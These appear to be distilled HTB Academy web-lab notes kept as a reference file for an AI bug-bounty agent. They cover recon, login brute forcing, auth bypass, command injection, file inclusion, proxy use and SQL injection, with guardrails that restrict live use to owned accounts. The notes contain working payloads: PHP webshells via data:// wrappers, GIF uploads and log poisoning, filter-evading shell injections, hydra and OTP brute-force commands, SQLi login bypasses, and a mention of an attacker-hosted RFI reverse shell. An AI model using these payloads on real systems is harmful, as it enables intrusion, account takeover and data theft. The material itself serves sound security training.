# HTB Academy — web modules

> Paraphrased source notes distilled 2026-12-15 from https://3bdo-fathi.github.io (mirror: `knowledge/3bdo-fathi/`). Part of skill `bb-hunt-methodology`; the Floor (`SYSTEM-PROMPT.md §1`) outranks every line here, and `SKILL.md §4` lists the standing overrides. Each `## Bucket summary` ends with the **floor flags** for this file — those items are reference-only. Techniques are leads for hypotheses, never evidence; prove on-target and pass the 8-gate.

## HTB Labs: Part 3 - Information Gathering (Web Edition)
source: https://3bdo-fathi.github.io/posts/htb-academy-part-3-information-gathering-web-edition/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-3-information-gathering-web-edition.md
relevance: osint-recon
### Topics (complete)
- Module spec / key takeaways — passive OSINT (CT logs, WHOIS, dorks), DNS enum, subdomain + vhost discovery, tech fingerprinting, correlating into an attack tree
- Executive summary — primary domain sits behind WAF/CDN; forgotten staging/dev subdomains are the soft spot
- WHOIS — registrar IANA ID, admin contact email via `whois | grep`
- Digging DNS — A record (nslookup), PTR reverse lookup (`dig -x`), MX records
- Subdomain brute-forcing — dnsenum with a SecLists DNS wordlist
- DNS zone transfers — `dig axfr` against the authoritative NS, grep/sort the dumped zone
- Virtual hosts — gobuster vhost on a non-standard port with `--append-domain`; vhost vs subdomain distinction (vhost needs no DNS record, selected by Host header)
- Fingerprinting — nikto software-ID tuning, curl body grep for generator/meta CMS, `curl -I` Server header for OS
- Creepy crawlies — ReconSpider (scrapy) crawl → results.json (emails, links, comments, cloud buckets)
- Web archives — Wayback snapshots addressed by timestamp in URL
- Capstone — whois → Server header → vhost brute → robots.txt hidden admin dir → recursive vhost brute on the found vhost → crawl dev vhost → leaked email + future API key in HTML comments
- Defense / MITRE / detection boilerplate — AXFR monitoring, rate-limit DNS, flag recon UAs (T1595.001, T1596.001, T1590.002, CWE-200)
### Techniques, checks & commands
- WHOIS: `whois tesla.com | grep admin` ; `whois inlanefreight.com | grep -i iana` — registrar IANA ID, admin/tech contact emails (pivot for reverse-whois).
- DNS: `nslookup target` (A) · `dig -x <ip>` or `nslookup <ip>` (PTR) · `nslookup -query=mx target` (MX). Reverse lookups expose naming convention of internal hosts.
- Subdomain brute: `dnsenum --enum inlanefreight.com -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-20000.txt` — diff against known list to spot net-new (e.g. `my.`).
- Zone transfer: map name in /etc/hosts if lab-only, then `dig axfr <zone> @<ns>`; filter `| grep ftp.admin.<zone>`; range max `| grep 10.10.200 | sort | head -1` (use `sort -V` / `sort -t. -k4 -n` for correct numeric order). Signal: full record dump incl. internal 10.x hosts and admin/ftp names; record count at bottom.
- VHost brute: `gobuster vhost -u http://inlanefreight.htb:<port> -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt --append-domain` — `--append-domain` makes gobuster send `word.inlanefreight.htb` in Host (without it, newer gobuster sends the bare word). Keep the non-default port in the URL.
- VHost vs subdomain: a subdomain has a DNS record; a vhost is a server-side Host-header route that may have no DNS at all → only Host fuzzing finds it. Add discovered vhosts to /etc/hosts (or send explicit `Host:`) before browsing.
- Recursive vhost: once `web1337.<zone>` is found, rerun vhost brute against it (`-u http://web1337.<zone>:<port>`) → `dev.web1337.<zone>`. Nested dev/staging levels are often less hardened.
- Fingerprint: `nikto -h <host> -Tuning b` (software identification only → Apache version, OS); `curl -s <host> | grep content` (meta generator → Joomla); `curl -I <host>` (Server header → nginx / Apache (Ubuntu)).
- robots.txt: Disallow entries are a map of hidden dirs (`/admin_h1dd3n`); fetch directly with `curl host:port/admin_h1dd3n/` — content (API key) exposed with no auth.
- Crawl: `sudo apt install python3-scrapy`; `python3 ReconSpider.py http://inlanefreight.com` → `results.json` with emails, links, external files, JS, comments; `cat results.json | grep report` surfaced an S3-style bucket host (`inlanefreight-comp133.s3.amazonaws.htb`); HTML comments leaked a future/rotating API key and a dev email.
- Wayback: `https://web.archive.org/web/YYYYMMDDhhmmss/<url>` — timestamp prefix picks the snapshot; old snapshots reveal prior domains (hackthebox.eu), redirects, retired content/endpoints.
- Decision rule: when CDN/WAF fronts the apex, spend effort on vhosts/dev subdomains/zone data; every discovered vhost re-seeds vhost brute, robots, and crawl.
### Maps to
- methodology/cards/recon/external-recon-methodology.md, methodology/cards/recon/fuzzing.md, methodology/RECON.md
- skills: `web2-recon`, `web-fuzzing`, `osint-methodology`, `bb-doctrine-recon`

## HTB Labs: Part 6 - Login Brute Forcing
source: https://3bdo-fathi.github.io/posts/htb-academy-part-6-login-brute-forcing/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-6-login-brute-forcing.md
relevance: web-bb-support (web parts = rate-limit/lockout/default-cred testing; SSH/FTP parts = infra-internal)
FLOOR FRAMING: in a bug-bounty engagement this whole module is re-cast as **rate-limit / lockout / weak-default-credential testing against operator-controlled accounts only**, at low volume, stopping at the first accepted attempt past the baselined limit. Never spray or stuff real users' accounts; never use leaked credential lists against a live target. The hydra commands below are kept as tool syntax reference (lab context) — in BB they are pointed only at your own account with a short list containing its known password.
### Topics (complete)
- Key takeaways — spraying (1 password × many users) vs vertical brute (many passwords × 1 user); hydra/medusa/ncrack; inspect form for anti-CSRF tokens; tune threads/delay to stay under lockout
- Basic HTTP auth (http-get) — combined `user:pass` default-credential list with hydra `-C`
- Basic auth with separate user/password lists — `-L/-P`, `-u` (loop users), `-f` (stop on first hit)
- Login form attacks — hydra `http-post-form` with `^USER^`/`^PASS^` placeholders and an `F=` failure marker
- Service authentication (SSH/FTP) — personalized wordlists with cupp; ssh brute script that auto-logs-in; post-access local FTP brute on 127.0.0.1
- Skills assessment 1 — Basic-auth default creds → admin login form brute
- Skills assessment 2 — username-anarchy usernames + cupp passwords filtered by password policy (sed/grep) → SSH, then local FTP
- Login Forms (newer module version) — failure string `Invalid credentials`
- Custom wordlists — username-anarchy + cupp; trim to company password policy with chained grep
- Defense / MITRE — T1110.001/.003/.004, CWE-307; Event 4625 thresholding, progressive delay + CAPTCHA, gateway rate-limit
### Techniques, checks & commands
- Default creds on HTTP Basic auth (a real, cheap BB check on admin panels/appliances/staging): `hydra -C /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt <ip> -s <port> http-get /` — `-C` takes `user:pass` colon-pairs; `http-get /` = Basic auth on the root path. Signal: one pair returns 200 instead of 401. BB: limit to the vendor's documented defaults (a handful of requests), not a 60-pair sweep.
- Separate lists: `hydra -l admin -P rockyou.txt -u -f <ip> -s <port> http-get /` ; `hydra -L /usr/share/seclists/Usernames/Names/names.txt -p admin -u -f ...` ; `-L ... -P ...`. Flags: `-l/-L` single user/list, `-p/-P` single pass/list, `-u` iterate users before passwords (spray order), `-f` exit after first valid pair, `-s` port.
- Form POST: `hydra -l admin -P rockyou.txt -f <ip> -s <port> http-post-form "/login.php:username=^USER^&password=^PASS^:F=<form name='login'"` — third field is the failure condition: `F=<string present on failure>` (here the login form HTML itself); `S=<string>` alternative for success marker; bare string (no prefix) is treated as failure string, e.g. `"/:username=^USER^&password=^PASS^:F=Invalid credentials"`. Param names must match the captured request (`user=^USER^&pass=^PASS^` on `/admin_login.php`).
- Pick the failure marker from a captured wrong-password response (Burp); a marker that also appears on success → every candidate "succeeds" (false positives).
- Lab pattern seen: Basic-auth gate with default creds (`user:password`) → behind it an admin form with a weak password — layered weak auth is common on staging.
- Rate-limit/lockout test (BB recast): on your own account, send N wrong passwords then the correct one; signal of missing control = correct password still accepted after N≫policy failures with no 429/lockout/CAPTCHA; record N, time window, response codes. Then try the card's key-rotation variants. Low volume; stop at first proof.
- Personalized lists: `sudo apt install cupp; cupp -i` (names, nicknames, birthdates DDMMYYYY, partner/child/pet/company, keywords, special-char suffix, random-number suffix, leet mode). Usernames: `git clone https://github.com/urbanadventurer/username-anarchy.git; ./username-anarchy/username-anarchy Harry Potter > hpotter.txt` (needs ruby) → jsmith, j.smith, smithj, etc. BB use: generate the *username format* oracle for your own test identities, and to check whether policy permits trivially-derived passwords on signup.
- Policy-trim a wordlist (cuts list ~5x): `sed -ri '/^.{,7}$/d' f; sed -ri '/[!-/:-@\[-`\{-~]+/!d' f; sed -ri '/[0-9]+/!d' f` or `grep -E '^.{6,}$' jane.txt | grep -E '[A-Z]' | grep -E '[a-z]' | grep -E '[0-9]' | grep -E '([!@#$%^&*].*){2,}' > jane-filtered.txt`. Password policy text shown on signup/after login is recon for this.
- Service brute (infra-only, lab): `hydra -l b.gates -P william.txt -u -f ssh://<ip>:<port>` ; post-login find other users `ls /home`, listening services `netstat -antp | grep -i list`, then `hydra -l m.gates -P rockyou-10.txt ftp://127.0.0.1` (wordlists left in home dirs). `ftp 127.0.0.1` then `get flag.txt`.
- Wordlists named: SecLists `Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt`, `Usernames/Names/names.txt`, rockyou.txt (+ rockyou-10/-30 subsets).
- Defender-side signals (what the target's control should do — and what you test for): progressive delay, CAPTCHA after consecutive failures, gateway/IP throttling, per-account lockout.
### Maps to
- methodology/cards/vuln/rate-limit-bypass.md, methodology/cards/vuln/login-bypass.md, methodology/cards/vuln/registration-vulnerabilities.md, methodology/cards/vuln/captcha-bypass.md
- skills: `rate-limit-bypass`, `ato`, `captcha-bypass`

## HTB Labs: Part 7 - Broken Authentication
source: https://3bdo-fathi.github.io/posts/htb-academy-part-7-broken-authentication/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-7-broken-authentication.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — multi-step auth logic flaws, session fixation (no ID regeneration on login), JWT tampering (alg none, weak HMAC, claim edits — named only, no lab), 2FA bypass (no rate limit, response manipulation, direct access), ASVS mapping
- Enumerating users — distinct "Unknown User" error = username oracle
- Password attacks — password reuse is the prominent weakness; trim rockyou to the displayed policy before guessing
- Brute-forcing password reset tokens — numeric reset token generated with `seq -w`, fuzzed via ffuf with a regex filter on the invalid-token message
- Brute-forcing 2FA codes — 4-digit OTP POST fuzz with the pre-2FA session cookie
- Vulnerable password reset — security question ("which city") guessable from a public world-cities list
- Authentication bypass via direct access — protected page 302s but still returns the page body; flip 302→200 in proxy (EAR)
- Authentication bypass via parameter modification — `admin.php?user_id=183` grants admin view; auth decided by a client-controlled param; enumerate ids with a curl loop
- Session tokens — attack on insufficient entropy; hex-encoded cookie containing user+role → decode, set role=admin, re-encode
- Skills assessment — username enum (ffuf) → policy-trimmed password guess → 2FA blocks → reuse pre-2FA session cookie against a protected page: 302 but body rendered (EAR)
- Defense / MITRE — T1078, T1556, T1539; CWE-287/384/640; impossible-travel, reset-endpoint audit, signed+expiring stateless tokens
### Techniques, checks & commands
- Username oracle: compare wrong-user vs wrong-password message ("Unknown User" / "Unknown username or password." vs "Invalid credentials."). Lab tool: `ffuf -w /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -u http://<t>/login.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "username=FUZZ&password=invalid" -fr "Unknown username or password." -s` (`-fr` = filter responses matching regex; `-s` silent). BB: prove the oracle with your own registered username vs a random one — two requests, no list.
- Policy recon via signup: attempt to register → server reveals password policy → trims guess space. Policy filters used: `grep '[[:upper:]]' rockyou.txt | grep '[[:lower:]]' | grep '[[:digit:]]' | grep -E '.{10}'` ; `grep -E '^[a-zA-Z0-9]{12}$' rockyou.txt | grep -E '[0-9]' | grep -E '[a-z]' | grep -E '[A-Z]'` (17048 left).
- Reset-token brute (short numeric): `seq -w 0 9999 > tokens.txt` (`-w` zero-pads to equal width; 6-digit OTP = 1,000,000 values) then `ffuf -w ./tokens.txt -u http://<t>/reset_password.php?token=FUZZ -fr "The provided token is invalid" -s`. BB: request reset for YOUR account B, measure attempts-before-invalidation/lockout and token length/entropy; stop at the first evidence the limit is absent (do not walk the full space against a real user).
- 2FA OTP brute: `ffuf -w ./tokens.txt -u http://<t>/2fa.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -b "PHPSESSID=<pre-2fa-session>" -d "otp=FUZZ" -fr "Invalid 2FA Code" -s`. Gotcha: after the correct code is accepted the session flips to authenticated and every later request also lacks the failure string → a wall of "hits"; the FIRST hit is the real code.
- Security-question reset: question like "city of birth" → finite public list: `cat world-cities.csv | cut -d ',' -f1 > city_wordlist.txt`, fuzz the answer param with the session cookie and `-fr "<wrong answer msg>"`. BB: on your own account, test whether answer attempts are rate-limited; finite-answer questions = weak recovery (CWE-640).
- Direct access / EAR: request `/admin.php` unauthenticated in Burp, intercept the response: 302 to login but body contains admin page → change status to `200 OK` to render, or just read the raw body. Oracle: body length of protected 302 ≫ normal empty redirect.
- Parameter-driven auth: login response exposes `user_id=183`; `admin.php?user_id=183` renders admin data without session check. Iterate ids with: `for USER_ID in {1..1000}; do RESPONSE=$(curl -s -G "$BASE_URL" --data-urlencode "user_id=$USER_ID"); echo "$RESPONSE" | grep -q "admin data" || ...; done` — floor: one foreign id proves it, no sweep.
- Session token entropy: short tokens or static components → brute-forceable/predictable. Cookie decoded in Burp Decoder as ASCII hex → `user=htb-stdnt;role=user` style → edit role to admin → re-encode hex → send to `admin.php` (path-scoped cookie matters: set it on the request to admin.php, not index.php).
- Capstone chain: valid creds but 2FA pending → take the pre-2FA PHPSESSID → replay it on a protected page in Repeater → 302 whose body holds the protected content = MFA not enforced server-side (EAR on the post-auth page).
- JWT (named only in intro): `alg:none`, weak HMAC secret, claim tampering — see JWT card.
### Maps to
- methodology/cards/vuln/reset-password.md, methodology/cards/vuln/2fa-bypass.md, methodology/cards/vuln/login-bypass.md, methodology/cards/vuln/hacking-with-cookies.md, methodology/cards/vuln/registration-vulnerabilities.md, methodology/cards/vuln/rate-limit-bypass.md, methodology/cards/vuln/idor.md, methodology/cards/vuln/hacking-jwt-json-web-tokens.md, methodology/cards/vuln/account-takeover.md
- skills: `ato`, `mfa-bypass`, `auth-bypass`, `cookie-security`, `jwt`, `rate-limit-bypass`

## HTB Labs: Part 8 - Command Injections
source: https://3bdo-fathi.github.io/posts/htb-academy-part-8-command-injections/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-8-command-injections.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — operators `;` `|` `&` `&&` `$()` backticks; filter evasion with `$IFS`, concatenation, wildcards, base64; blind via `sleep` and OOB DNS/HTTP; reverse shell (lab); replace `system()/exec()/passthru()` with argv-style APIs
- Detection — ping-style IP field; front-end rejects operators with "Please match the requested format."
- Injecting commands — the validation is an HTML5 `pattern=` regex in page source (client-side only) → bypass by sending via proxy
- Other injection operators — `%0a` newline, `%26` `&`, `%7c` `|`; pipe shows only injected command's output
- Identifying filters — test operators one at a time; here `&` and `|` blacklisted, `%0a` allowed
- Bypassing space filters — `%20` blocked → brace expansion `{ls,-la}` (also `${IFS}`, `%09`)
- Bypassing other blacklisted characters — slice env vars: `${PATH:0:1}` = `/`
- Bypassing blacklisted commands — quote-splitting `c'a't`
- Advanced command obfuscation — base64-encode whole pipeline, decode+exec via here-string
- Skills assessment — file manager "move" feature: `from` param reaches `mv`; payload with `%3b`, quote-split cat, `${IFS}`, `${PATH:0:1}`; error message echoes output
- Defense / MITRE — T1059/T1190/T1027, CWE-78; alert on web procs spawning shells; log separators incl. `%0A` `%26`
### Techniques, checks & commands
- Recon: view source for `<input pattern="...">` / JS regex on the field → client-side only; send the raw request through Burp Repeater to skip it. Signal: server processes what the browser refused.
- Operator matrix (append to a valid value, URL-encoded): `127.0.0.1%0awhoami` (newline), `127.0.0.1%26whoami` (&), `127.0.0.1%7cwhoami` (| — output of injected command only → cleanest oracle), `;`, `&&`, `||`, `` ` ` ``, `$()`.
- Filter identification: send each operator alone (`127.0.0.1%26`, `127.0.0.1%7c`, `127.0.0.1%0a`) and note which return "Invalid input" — map the blacklist char by char before building a payload.
- Space bypass: `%09` (tab), `${IFS}`, brace expansion `{ls,-la}` (bash inserts the spaces). Ex: `127.0.0.1%0a{ls,-la}`.
- Slash/char bypass via env-var slicing: `echo ${PATH:0:1}` → `/`; `127.0.0.1%0a{ls,${PATH:0:1}home}`; other chars from other vars (`${LS_COLORS:10:1}` is cited in HTB material as yielding `;` — post author marks it untested; verify with `echo` locally on the same distro before relying).
- Command-name blacklist bypass: inject quotes inside the word — `c'a't` / `c"a"t` (shell drops empty-quote pairs; quotes must be even and of one type). Full: `127.0.0.1%0a{c'a't,${PATH:0:1}home${PATH:0:1}1nj3c70r${PATH:0:1}flag.txt}`.
- Base64 wrapper (defeats keyword + char filters at once): locally `echo -n 'find /usr/share/ | grep root | grep mysql | tail -n 1' | base64` (`-n` avoids encoding a trailing newline) → payload `%0abash<<<$(base64%09-d<<<ZmluZCAvdXNyL3NoYXJlLyB8IGdyZXAgcm9vdCB8IGdyZXAgbXlzcWwgfCB0YWlsIC1uIDE=)` (here-string `<<<` avoids a `|`; `%09` replaces space).
- Hidden sinks: features that wrap shell file ops — file manager move/copy (`from`/`to` params → `mv`), rename, archive, convert. Payload in `from`: `%3bc'a't${IFS}${PATH:0:1}..${PATH:0:1}..${PATH:0:1}..${PATH:0:1}..${PATH:0:1}flag.txt;` (= `;cat /../../../../flag.txt;`). Output arrives inside the app's error message (search the response for the 2nd "error").
- Blind: `sleep` time delay, OOB DNS/HTTP (covered in takeaways only, no lab). BB proof stays `id`/`whoami` or a unique OOB token; no reverse shells.
### Maps to
- methodology/cards/vuln/command-injection.md, methodology/cards/vuln/proxy-waf-protections-bypass.md
- skills: `command-injection`, `rce`, `waf-bypass`

## HTB Labs: Part 9 - File Inclusion
source: https://3bdo-fathi.github.io/posts/htb-academy-part-9-file-inclusion/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-9-file-inclusion.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — traversal (`../`, `..%2f`, absolute, null byte), PHP wrappers (`php://filter`, `php://input`, `data://`), log poisoning (Apache/Nginx/SSH/mail logs), session-file poisoning, RFI over HTTP/FTP when `allow_url_include` is on
- Local file inclusion basics — `?language=en.php` → `../../../../etc/passwd`; depth from /var/www/html/languages; reading arbitrary files (/usr/share/flags/flag.txt)
- Basic bypasses — app requires `languages/` prefix and strips `../` once → `languages/....//....//....//....//flag.txt`
- PHP filters — fuzz for `.php` pages (all status codes matter), then `php://filter/read=convert.base64-encode/resource=configure` to read source (creds in config)
- PHP wrappers — read php.ini via filter to confirm `allow_url_include`; `data://text/plain;base64,` webshell RCE
- Remote file inclusion — confirm with a local URL first (`http://127.0.0.1:80/index.php`), then include attacker-hosted PHP (lab used reverse shell)
- LFI and file uploads — `GIF8` magic-byte prefixed PHP uploaded as avatar → include `./profile_images/shell.gif`
- Log poisoning — PHP session file poisoning (`/var/lib/php/sessions/sess_<PHPSESSID>`), Apache access.log User-Agent poisoning
- Automated scanning — ffuf param discovery (burp-parameter-names.txt, `-fs`) then value fuzz with LFI-Jhaddix.txt
- File inclusion prevention — find php.ini, set `disable_functions = system`, observe error.log "system() has been disabled for security reasons"; disable allow_url_include/allow_url_fopen; open_basedir/chroot/containers
- Skills assessment — `?page=` resists traversal; ffuf page names → `index` → php://filter on index reveals hidden `ilf_admin/index.php` → `?log=` LFI (5x `../`) → nginx access.log UA poisoning → RCE
- Defense / MITRE — T1059, T1083, T1505.003; CWE-22, CWE-98; log/block `../`, `..%2f`, `....//`, wrappers
### Techniques, checks & commands
- Observable: a param carrying a filename (`language=en.php`, `page=contact`, `view=`, `log=`). Traversal depth = webroot depth + subdir (`/var/www/html/languages` → 4×`../`); over-traversal is harmless, so long chains (`../` ×20) also work.
- Approved-path + non-recursive strip: `?language=languages/....//....//....//....//flag.txt` (the single-pass `../` removal turns `....//` into `../`; keep the mandatory prefix).
- Source read: `?language=php://filter/read=convert.base64-encode/resource=configure` (app appends `.php`, so omit extension) → base64 decode → secrets/DB creds/hidden routes. Before it, enumerate PHP pages: `ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-small.txt:FUZZ -u http://<t>/FUZZ.php` — 302/403 hits are still includable files.
- Hidden route discovery: read `index` itself via filter — the server-side source contained a line/route (`ilf_admin/index.php`) absent from rendered HTML.
- Config recon before RCE: Server header → Apache ⇒ `php://filter/read=convert.base64-encode/resource=../../../../etc/php/7.4/apache2/php.ini` (Nginx/FPM: `/etc/php/X.Y/fpm/php.ini`); grep `allow_url_include` (needed for `data://`, `php://input`, RFI) and `disable_functions`.
- data:// RCE: `echo '<?php system($_GET["cmd"]); ?>' | base64` → `?language=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWyJjbWQiXSk7ID8%2BCg%3D%3D&cmd=id` (URL-encode `+` `=` as `%2B` `%3D`). BB: replace with a benign marker `<?php echo 'mk-<rand>'; ?>` or `id` only.
- RFI: first include a local URL `?language=http://127.0.0.1:80/index.php` — proves URL include works and is not WAF-blocked (also an SSRF primitive: internal-port reachability). Then `?language=http://<attacker>:8080/x.php` served by `python3 -m http.server 8080`; also FTP/SMB variants. Note: `allow_url_include=On` is necessary but not sufficient. BB: host only a benign marker on your own box; the lab's reverse shell (`fsockopen` + `proc_open('/bin/sh', ...)`, `nc -lnvp 4444`) is lab-only.
- Upload + LFI: `echo 'GIF8<?php system($_GET["cmd"]); ?>' > shell.gif` (GIF magic bytes pass type sniffing), upload as avatar, include `?language=./profile_images/shell.gif&cmd=id` — the include executes PHP regardless of extension.
- Session poisoning: cookie `PHPSESSID=<v>` → include `/var/lib/php/sessions/sess_<v>`; if a request param (language) is reflected into the session file, set it to `%3C%3Fphp%20system%28%24_GET%5B%22cmd%22%5D%29%3B%3F%3E` then include the sess file with `&cmd=pwd`. Each include may rewrite the session (re-poison per command).
- Access-log poisoning: include `/var/log/apache2/access.log` (or `/var/log/nginx/access.log` — pick from the Server header); set `User-Agent: <?php system($_GET['cmd']); ?>`, then `?language=/var/log/apache2/access.log&cmd=ls /`. Variant: hard-code the command in the UA `<?php system('cat /x.txt');?>`. Fragility: a malformed PHP fragment written into the log causes a parse error on every later include — get the payload right first time (author needed several attempts). Floor: poisoning writes to a shared server log; use a benign echo marker and record it for cleanup.
- Automated discovery: `ffuf -w burp-parameter-names.txt:FUZZ -u 'http://<t>/index.php?FUZZ=value' -fs 2309 -s` (filter the default response size; `-s` silent) → `view`; then `ffuf -w LFI-Jhaddix.txt:FUZZ -u 'http://<t>/index.php?view=FUZZ' -fs 1935 -s`; then confirm manually. Page-name fuzz: `ffuf -w Directories_All.wordlist:FUZZ -u 'http://<t>/index.php?page=FUZZ' -fs 4322 -s`.
- Defender signal useful to attackers: with `disable_functions` containing `system`, PHP logs "system() has been disabled for security reasons" — if exec fails silently after a confirmed include, assume disable_functions and try other exec functions / disable_functions bypass cards.
- Prevention list: disable `allow_url_include`/`allow_url_fopen`, `open_basedir`, chroot/container, whitelist mapping of page ids to files.
### Maps to
- methodology/cards/vuln/file-inclusion.md, methodology/cards/vuln/lfi2rce-via-php-filters.md, methodology/cards/vuln/file-upload.md, methodology/cards/tech/php-useful-functions-disable_functions-open_basedir-bypass.md, methodology/cards/tech/php-tricks-esp.md, methodology/cards/recon/fuzzing.md, methodology/cards/vuln/ssrf-server-side-request-forgery.md
- skills: `file-inclusion`, `php-disable-functions-bypass`, `file-upload`, `rce`, `web-fuzzing`

## HTB Labs: Part 14 - Using Web Proxies
source: https://3bdo-fathi.github.io/posts/htb-academy-part-14-using-web-proxies/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-14-using-web-proxies.md
relevance: web-bb-support (tooling)
SYSTEM NOTE: Floor §1.7 routes authenticated target traffic through Chrome directly with no intercepting proxy; Burp/ZAP workflows below are kept as tooling reference (labs, desk replay of captured HARs, payload-processing design) — not as the live capture path.
### Topics (complete)
- Intro — launching Burp (`burpsuite`) and its built-in Chromium browser
- Intercepting web requests — client-side numeric-only field bypassed by editing the intercepted POST (`ip=232;ls;`) → command injection
- Repeating requests — Send to Repeater, iterate commands quickly (`find / -type f -name flag.txt 2>/dev/null`)
- Encoding/decoding — Burp Decoder: string base64-encoded 4× then URL-encoded; peel layer by layer
- Proxying tools — route Metasploit through Burp with `set PROXIES HTTP:127.0.0.1:8080` to see exactly what a module sends (`http_put` body "msf test file")
- Burp Intruder — `/admin/§FUZZ§.html` with SecLists `common.txt`, filter to 2xx
- ZAP Fuzzer (done in Burp) — cookie = md5(username); fuzz with `top-usernames-shortlist.txt` + payload-processing Hash→MD5; outlier response length = hit
- ZAP Scanner — install (`sudo snap install zaproxy --classic`), Ajax Spider → finds `devtools/ping.php`; Active Scan flags command injection → `?ip=127.0.0.1;cat%20/flag.txt`
- Skills assessment — disabled button enabled via DevTools Inspector, replayed in Repeater until a non-default response; admin.php cookie encoded ASCII-hex→base64 around a 31-char md5 prefix; brute last char with payload rules (prefix → base64 → ASCII hex); capture Metasploit `coldfusion_locale_traversal` request (`/CFIDE/administrator/..`)
- Defense / MITRE — T1595.002, T1071.001, CWE-200; log incrementing-param floods, HSTS/pinning, WAF
### Techniques, checks & commands
- Client-side constraints (numeric `type=number`, `disabled` attribute, JS validation) are not controls: edit the raw request (or remove `disabled` in Inspector) and observe server behaviour. Signal: server accepts the value/action the UI forbade.
- Intercept the RESPONSE too (Burp: right-click → Do intercept → Response to this request) to read Set-Cookie, change status codes, or strip `disabled` before render.
- Non-deterministic endpoints (`/lucky.php`): replay the same request several times in Repeater and diff every response — the interesting branch may be probabilistic.
- Layered encodings: decode iteratively (base64 ×4 → URL; ASCII-hex → base64 → md5) until the value is recognizable; record the exact encoding chain, then rebuild it in reverse for tampered values.
- Cookie = hash(username) (md5 of `guest`) → predictable session: Intruder position `Cookie: cookie=§FUZZ§`, payloads `/usr/share/seclists/Usernames/top-usernames-shortlist.txt`, Payload Processing → Hash → MD5; hit = response length outlier. BB: compute md5 of YOUR second account's username and show it authenticates as that account (one request).
- Payload Processing chain order matters: Add prefix (31-char partial hash) → Base64-encode → Encode as ASCII hex, applied in sequence per payload; wordlist `/usr/share/seclists/Fuzzing/alphanum-case.txt` brute-forces the missing last char.
- Intruder content discovery: path `/admin/§FUZZ§.html`, Simple list from `/usr/share/seclists/Discovery/Web-Content/common.txt`, results filter → only 2xx.
- See what a tool sends: Metasploit `use auxiliary/scanner/http/http_put; set RHOST ..; set RPORT ..; set PROXIES HTTP:127.0.0.1:8080; run` (same for `auxiliary/scanner/http/coldfusion_locale_traversal` → reveals `/CFIDE/administrator/..` path) — capture, then replay/adjust manually when the module misbehaves.
- ZAP: Tools → Ajax Spider (JS-rendered crawl) → Tools → Active Scan on found pages; alert "Remote OS Command Injection" → verify manually.
- Extensions named: Logger++, Turbo Intruder; Intruder attack types Sniper/Pitchfork; upstream SOCKS/HTTP proxy chaining; Caido as alternative.
### Maps to
- methodology/cards/tool/burp-suite.md, methodology/cards/vuln/hacking-with-cookies.md, methodology/cards/vuln/command-injection.md, methodology/cards/tech/adobe-coldfusion.md, methodology/cards/recon/fuzzing.md, methodology/cards/vuln/business-logic-vulnerabilities.md
- skills: `cookie-security`, `web-fuzzing`, `command-injection`

## HTB Labs: Part 17 - SQL Injection Fundamentals
source: https://3bdo-fathi.github.io/posts/htb-academy-part-17-sql-injection-fundamentals/  ·  file: knowledge/3bdo-fathi/htb-academy/htb-academy-part-17-sql-injection-fundamentals.md
relevance: web-bb-core
### Topics (complete)
- Key takeaways — breaking query syntax, UNION column-count via ORDER BY, information_schema enumeration, blind boolean/time (`AND 1=1`, `SLEEP()`), file read/write (`LOAD_FILE`, `INTO OUTFILE`)
- MySQL client — `mysql -h <ip> -u <user> -P <port> -p<password>` (no space after `-p`)
- Intro to MySQL / SQL statements — `show databases; use employees; show tables; describe departments; select ... where ...`
- Query results — `LIKE 'Bar%'`, `DATE(hire_date)='1990-01-01'`
- SQL operators — `COUNT(*)`, `OR`, `NOT LIKE '%engineer%'`; operator precedence
- Subverting query logic — `tom' or '1'='1`; comment `tom'-- -`
- Using comments — paren-wrapped WHERE: `x') or (id = 5) -- ` to log in as a specific row id
- Union clause — union of mismatched tables needs equal column counts (pad with NULL/aliases)
- Union injection — ORDER BY N to count (error at N+1), `UNION SELECT 1,2,3,4-- -`, place `user()` in a reflected column
- Database enumeration — `UNION SELECT 1,password,3,4 FROM ilfreight.users WHERE username='newuser'-- -` (db.table qualified)
- Reading files — check FILE privilege via `information_schema.user_privileges`; `LOAD_FILE("/var/www/html/search.php")`; view page source to see PHP; follow `include 'config.php'` to DB password
- Writing files — check `secure_file_priv` via `information_schema.global_variables`; `INTO OUTFILE '/var/www/html/shell.php'`
- Skills assessment — login bypass with `cn' UNION select 1,2,3-- -` (synthetic row satisfies row-count check) → dashboard search SQLi (5 cols) → OUTFILE into writable subdir `/var/www/html/dashboard/`
- Defense / MITRE — T1190, T1003, T1505.003; CWE-89; prepared statements, log `UNION SELECT`/`SLEEP()`/`BENCHMARK()`/`waitfor delay`, drop xp_cmdshell, revoke FILE
### Techniques, checks & commands
- Comment form: MySQL `-- ` needs trailing whitespace → write `-- -`; `#` alternative (URL-encode as `%23` in URLs).
- Login bypass variants: `tom' or '1'='1` (password any); `tom'-- -` (comments out password check); paren-wrapped query `x') or (id = 5) -- ` to select a specific row (choose YOUR test account's id, not admin, under the floor); UNION synthetic row `cn' UNION select 1,2,3-- -` when the app only checks that a row came back (column count by trial).
- Column count: `' order by 1-- -` … increment until error (`' order by 5-- -` fails ⇒ 4 cols); confirm with `cn' UNION select 1,2,3,4-- -`; find which positions render.
- Fingerprint/user: `jp' UNION SELECT 1,user(),3,4-- -` → `root@localhost` (DB runs as root = FILE likely). Also `@@version`, `database()`.
- Schema enumeration: `information_schema.schemata` / `.tables` / `.columns`, then `UNION SELECT 1,password,3,4 FROM ilfreight.users WHERE username='newuser'-- -` (always db-qualify cross-database). Floor: one own/planted row, not a dump.
